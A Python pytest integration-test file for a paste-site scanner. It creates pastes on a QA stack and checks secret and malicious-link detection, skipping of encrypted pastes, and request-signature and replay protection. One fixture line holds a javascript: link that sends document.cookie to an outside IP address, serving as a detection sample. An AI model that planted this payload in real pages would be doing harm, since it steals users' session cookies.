import asyncio
import hashlib
import io
import itertools
import json
import os
import secrets
from collections.abc import AsyncIterator
from dataclasses import dataclass
from pathlib import Path

import httpx
import pytest
import pytest_asyncio

from doxland_scanner import RULESET
from doxland_scanner.config import Config, LogLevel, Secret, load, parse_valkey_url
from doxland_scanner.core import CoreClient, CoreError, FetchOutcome, ScanTarget, SubmitOutcome
from doxland_scanner.events import Event
from doxland_scanner.findings import Finding, FlagType, LineEvidence, Severity
from doxland_scanner.logs import Telemetry, configure
from doxland_scanner.metrics import ScannerMetrics
from doxland_scanner.pool import DetectorPool
from doxland_scanner.processor import Processor, Result
from doxland_scanner.service import valkey_client
from doxland_scanner.signing import Signer
from doxland_scanner.store import ScanStore
from tests.conftest import QA
from tests.helpers import REPO, joined

CORE_PUBLIC = "http://127.0.0.1:21090"
CORE_READY = "http://127.0.0.1:21092/readyz"
SCANNER_ENV = QA / "secrets" / "scanner.env"


def _env_file(path: Path) -> dict[str, str]:
    values: dict[str, str] = {}
    for line in path.read_text(encoding="utf-8").splitlines():
        name, sep, value = line.partition("=")
        if sep and name.strip() and not name.startswith("#"):
            values[name.strip()] = value.strip()
    return values


def _core_ready() -> bool:
    try:
        return httpx.get(CORE_READY, timeout=2.0, trust_env=False).status_code == 200
    except httpx.HTTPError:
        return False


def _solve(challenge: str, bits: int) -> str:
    target = 1 << (256 - bits)
    for nonce in itertools.count():
        digest = hashlib.sha256(f"{challenge}:{nonce}".encode()).digest()
        if int.from_bytes(digest) < target:
            return str(nonce)
    raise AssertionError(challenge)


@dataclass
class Live:
    config: Config
    public: httpx.AsyncClient
    core: CoreClient
    store: ScanStore


@pytest_asyncio.fixture
async def live() -> AsyncIterator[Live]:
    if not os.access(SCANNER_ENV, os.R_OK) or not _core_ready():
        pytest.skip("core is not answering on the QA stack")
    test_url = os.environ.get("DOXLAND_SCANNER_TEST_VALKEY_URL")
    if test_url is None:
        pytest.skip("DOXLAND_SCANNER_TEST_VALKEY_URL is not set")
    config = load(_env_file(SCANNER_ENV))
    client = valkey_client(parse_valkey_url(test_url, "DOXLAND_SCANNER_TEST_VALKEY_URL"))
    core = CoreClient(config.core, Signer(config.key_id, config.key))
    public = httpx.AsyncClient(base_url=CORE_PUBLIC, trust_env=False, timeout=30.0)
    try:
        yield Live(config, public, core, ScanStore(client, RULESET))
    finally:
        await public.aclose()
        await core.aclose()
        await client.aclose()


async def _create(live: Live, content: str, encrypted: bool = False) -> tuple[str, str | None]:
    challenge = await live.public.get("/api/v1/pow/challenge", params={"scope": "paste"})
    assert challenge.status_code == 200, challenge.text
    pow_body = challenge.json()
    body = {
        "title": "" if encrypted else "scanner e2e",
        "content": content,
        "syntax": "text",
        "expiry": "1h",
        "visibility": "unlisted" if encrypted else "public",
        "burn_after_read": False,
        "password": None,
        "encrypted": encrypted,
        "comments_enabled": False,
        "pow": {
            "challenge": pow_body["challenge"],
            "nonce": _solve(pow_body["challenge"], int(pow_body["bits"])),
        },
    }
    reply = await live.public.post("/api/v1/pastes", json=body)
    if reply.status_code == 429:
        pytest.skip("core rate limited paste creation")
    assert reply.status_code == 201, reply.text
    created = reply.json()
    return str(created["paste"]["id"]), created.get("delete_token")


async def _delete(live: Live, paste_id: str, token: str | None) -> None:
    if token is not None:
        await live.public.delete(f"/api/v1/pastes/{paste_id}", headers={"X-Delete-Token": token})


def _envelope() -> str:
    vectors = json.loads((REPO / "docs" / "vectors" / "e2e-v2.json").read_text(encoding="utf-8"))
    return next(str(case["armored"]) for case in vectors["pastes"] if case["name"] == "key_empty")


@pytest.mark.asyncio
async def test_full_scan_against_real_core(live: Live, pool: DetectorPool) -> None:
    token_body = secrets.token_hex(10)
    content = joined(
        "deploy notes\n",
        "GITLAB=",
        "gl",
        "pat-",
        token_body,
        "\n<a href=\"javascript:fetch('//198.51.99.4/'+document.cookie)\">x</a>\n",
    )
    paste_id, token = await _create(live, content)
    try:
        target = await live.core.fetch(paste_id)
        assert isinstance(target, ScanTarget)
        assert target.content == content
        assert target.status == "active"
        assert target.visibility == "public"
        metrics = ScannerMetrics()
        telemetry = Telemetry(metrics, configure(LogLevel.DEBUG, io.StringIO()))
        processor = Processor(live.core, live.store, pool, telemetry)
        event = Event("1-0", "paste.created", paste_id, None, False, target.blob_hash, None)
        assert (await processor.process(event)).result is Result.FLAGGED
        assert metrics.flags.value("secret_leak", "high") == 1
        assert metrics.flags.value("malicious_link", "high") == 1
        assert (await processor.process(event)).result is Result.DUPLICATE
        output = await pool.scan(target.content)
        assert {finding.detector for finding in output.findings} == {
            "secret.gitlab_token",
            "link.script_uri",
        }
        for finding in output.findings:
            outcome = await live.core.submit(finding, paste_id, target.blob_hash)
            assert outcome is SubmitOutcome.EXISTING
        stale = await live.core.submit(output.findings[0], paste_id, "00" * 32)
        assert stale is SubmitOutcome.STALE
    finally:
        await _delete(live, paste_id, token)
    assert await live.core.fetch(paste_id) is FetchOutcome.GONE


@pytest.mark.asyncio
async def test_encrypted_paste_is_never_scanned(live: Live) -> None:
    paste_id, token = await _create(live, _envelope(), encrypted=True)
    try:
        assert await live.core.fetch(paste_id) is FetchOutcome.NOT_SCANNABLE
    finally:
        await _delete(live, paste_id, token)


@pytest.mark.asyncio
async def test_core_enforces_signature_and_replay(live: Live) -> None:
    assert await live.core.ready()
    wrong = CoreClient(live.config.core, Signer(live.config.key_id, Secret(bytes(32))))
    try:
        with pytest.raises(CoreError) as caught:
            await wrong.fetch("Ab3dE5gH9jK1")
        assert caught.value.code == "status_401"
    finally:
        await wrong.aclose()
    signer = Signer(live.config.key_id, live.config.key)
    headers = signer.headers("GET", "/internal/v1/languages", "", b"")
    async with httpx.AsyncClient(base_url=live.config.core.base_url, trust_env=False) as raw:
        first = await raw.get("/internal/v1/languages", headers=headers)
        second = await raw.get("/internal/v1/languages", headers=headers)
        forged = await raw.get(
            "/internal/v1/languages",
            headers={
                **signer.headers("GET", "/internal/v1/languages", "", b""),
                "X-Doxland-Actor": "anon",
            },
        )
    assert first.status_code == 200
    assert second.status_code == 401
    assert forged.status_code == 401


def _stack_scanner_ready() -> bool:
    try:
        reply = httpx.get("http://127.0.0.1:21095/readyz", timeout=2.0, trust_env=False)
    except httpx.HTTPError:
        return False
    return reply.status_code == 200


@pytest.mark.asyncio
async def test_stack_scanner_flags_pastes_from_the_stream(live: Live) -> None:
    if not _stack_scanner_ready():
        pytest.skip("the stack scanner is not running")
    content = joined("token: ", "gl", "pat-", secrets.token_hex(10), "\n")
    paste_id, token = await _create(live, content)
    stream_client = valkey_client(live.config.valkey)
    stream_store = ScanStore(stream_client, RULESET)
    try:
        target = await live.core.fetch(paste_id)
        assert isinstance(target, ScanTarget)
        async with asyncio.timeout(30):
            while not await stream_store.is_done(paste_id, target.blob_hash, target.title_tag):
                await asyncio.sleep(0.2)
        finding = Finding(
            "secret.gitlab_token",
            FlagType.SECRET_LEAK,
            Severity.HIGH,
            "GitLab personal access token",
            (LineEvidence(1, "probe"),),
        )
        assert await live.core.submit(finding, paste_id, target.blob_hash) is (
            SubmitOutcome.EXISTING
        )
    finally:
        await stream_client.aclose()
        await _delete(live, paste_id, token)
